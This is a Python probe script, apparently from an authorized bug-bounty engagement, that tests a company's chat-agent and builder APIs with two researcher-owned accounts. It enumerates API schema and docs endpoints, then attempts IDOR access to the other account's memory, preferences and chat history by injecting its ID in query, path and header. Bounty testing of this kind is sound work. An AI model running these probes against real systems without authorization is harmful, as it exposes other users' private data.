#!/usr/bin/env python3
"""chat-agent + builder-api authenticated battery.
Researcher-owned accounts only (a@/b@ tolvix). GET-first; POST only as
validation-error probe with empty/minimal bodies. Handle header everywhere.
"""
import json, sys, time, urllib.parse
import requests

H1 = {"X-HackerOne-Handle": "xxssrf", "Accept": "application/json"}
CAIRO = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())

def load(path, key="token"):
    d = json.load(open(path))
    return d[key] if key in d else d

PT_B = load("/home/z/my-project/secrets/tokens/ct-portal-token-b.json")   # b@ CT portal JWT (11h)
PT_A = load("/home/z/my-project/secrets/tokens/ct-portal-token.json")     # a@ CT portal JWT
B_ID = "397376bc-6280-421f-b684-c1fd633d10b3"   # b@ account (chat-agent == portal sub)
A_ID = "4cb02cb5-19b9-4251-96fd-977a9cd4deb6"   # a@ account (chat-agent memory)

s = requests.Session(); s.trust_env = True
CHAT = "https://chat-agent.corporatetools.com"
results = {"captured": CAIRO, "attacker": "b@tolvix.xyz (ct portal JWT bearer)", "tests": []}

def probe(url, tag, bearer=PT_B, extra_headers=None, timeout=15):
    h = dict(H1)
    if bearer: h["Authorization"] = "Bearer " + bearer
    if extra_headers: h.update(extra_headers)
    try:
        r = s.get(url, headers=h, timeout=timeout)
        body = r.text[:400]
        results["tests"].append({"test": tag, "method": "GET", "url": url,
                                 "status": r.status_code, "len": len(r.text), "body": body})
        return r
    except Exception as e:
        results["tests"].append({"test": tag, "url": url, "error": str(e)[:200]})
        return None

# --- 1. schema discovery ---
probe(CHAT + "/openapi.json", "openapi_bearer")
probe(CHAT + "/docs", "docs_bearer")
probe(CHAT + "/redoc", "redoc_bearer")
probe(CHAT + "/api/openapi.json", "api_openapi_bearer")

# --- 2. baseline own-account reads (b@) ---
for p in ["/preferences", "/memory", "/chat/history", "/chat/conversations",
          "/conversations", "/history", "/threads", "/sessions", "/chat", "/me", "/account"]:
    probe(CHAT + p, "own_" + p.strip("/").replace("/", "_"))

# --- 3. foreign account_id injection (a@ account via b@ session) ---
probe(CHAT + f"/memory?account_id={A_ID}", "idor_memory_qparam")
probe(CHAT + f"/preferences?account_id={A_ID}", "idor_prefs_qparam")
probe(CHAT + f"/memory/{A_ID}", "idor_memory_path")
probe(CHAT + f"/chat/history?account_id={A_ID}", "idor_history_qparam")
probe(CHAT + f"/chat/history/{A_ID}", "idor_history_path")
probe(CHAT + "/memory", "idor_memory_header", extra_headers={"X-Account-Id": A_ID})
probe(CHAT + "/chat/history", "idor_history_header", extra_headers={"X-Account-Id": A_ID})

json.dump(results, open("runs/corporatetools/chat-agent-idor.json", "w"), indent=1)

# --- 4. builder-api auth battery ---
bres = {"captured": CAIRO, "bearer": "ct portal JWT (b@)", "tests": []}
bhosts = ["https://api.dev.builder.corporatetools.com", "https://builder.corporatetools.com"]
for host in bhosts:
    for p in ["/openapi.json", "/docs", "/api/_bh", "/", "/version"]:
        url = host + p
        try:
            r = s.get(url, headers={**H1, "Authorization": "Bearer " + PT_B}, timeout=15)
            bres["tests"].append({"host": host, "path": p, "status": r.status_code,
                                  "len": len(r.text), "body": r.text[:300]})
        except Exception as e:
            bres["tests"].append({"host": host, "path": p, "error": str(e)[:160]})
json.dump(bres, open("runs/corporatetools/builder-api-auth.json", "w"), indent=1)

# --- 5. quick summary ---
for t in results["tests"]:
    if t.get("status") and t["status"] != 404:
        print(f"[chat] {t['test']:32} {t['status']} len={t.get('len')} {t.get('body','')[:120]}")
print("---BUILDER---")
for t in bres["tests"]:
    print(f"[bld] {t['host'].split('//')[1]:36} {t['path']:14} {t.get('status', t.get('error',''))} len={t.get('len')} {t.get('body','')[:100]}")
